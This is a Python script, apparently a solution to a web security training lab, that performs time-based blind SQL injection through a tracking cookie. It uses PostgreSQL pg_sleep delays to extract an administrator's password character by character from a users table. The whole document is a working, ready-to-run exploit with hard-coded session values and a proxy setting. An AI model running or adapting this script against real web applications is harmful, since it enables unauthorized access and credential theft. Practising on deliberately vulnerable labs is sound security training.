import requests
import sys
import urllib3
import urllib

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}

def sqli_password(url):
    password_extracted = ""
    for i in range(1, 21):
        for j in range(32, 126):
            sqli_payload = "' || (select case when (username='administrator' and ascii(substr(password, %s, 1))='%s') then pg_sleep(10) else pg_sleep(-1) end from users) || '" % (i, j)
            sqli_payload_encoded = urllib.parse.quote(sqli_payload)
            cookie = {'TrackingId' : 'EPppa94DiIwu8jBP' + sqli_payload_encoded, 'session' : '89mDRYHQJ4nRluIyYanl9OfGXQqMayq8'}
            r = requests.get(url, cookies=cookie, verify=False, proxies=proxies)
            if int(r.elapsed.total_seconds()) > 9:
                password_extracted += chr(j)
                sys.stdout.write('\r' + password_extracted)
                sys.stdout.flush()
                break
            else:
                sys.stdout.write('\r' + password_extracted + chr(j))
                sys.stdout.flush()
                
def main():
    if len(sys.argv) != 2:
        print("(+) Usage: %s <url>" % sys.argv[0])
        print("(+) Example: %s http://example.com/login" % sys.argv[0])

    url = sys.argv[1]
    print("(+) Retrieving administrator password...")
    sqli_password(url)


if __name__ == "__main__":
    main()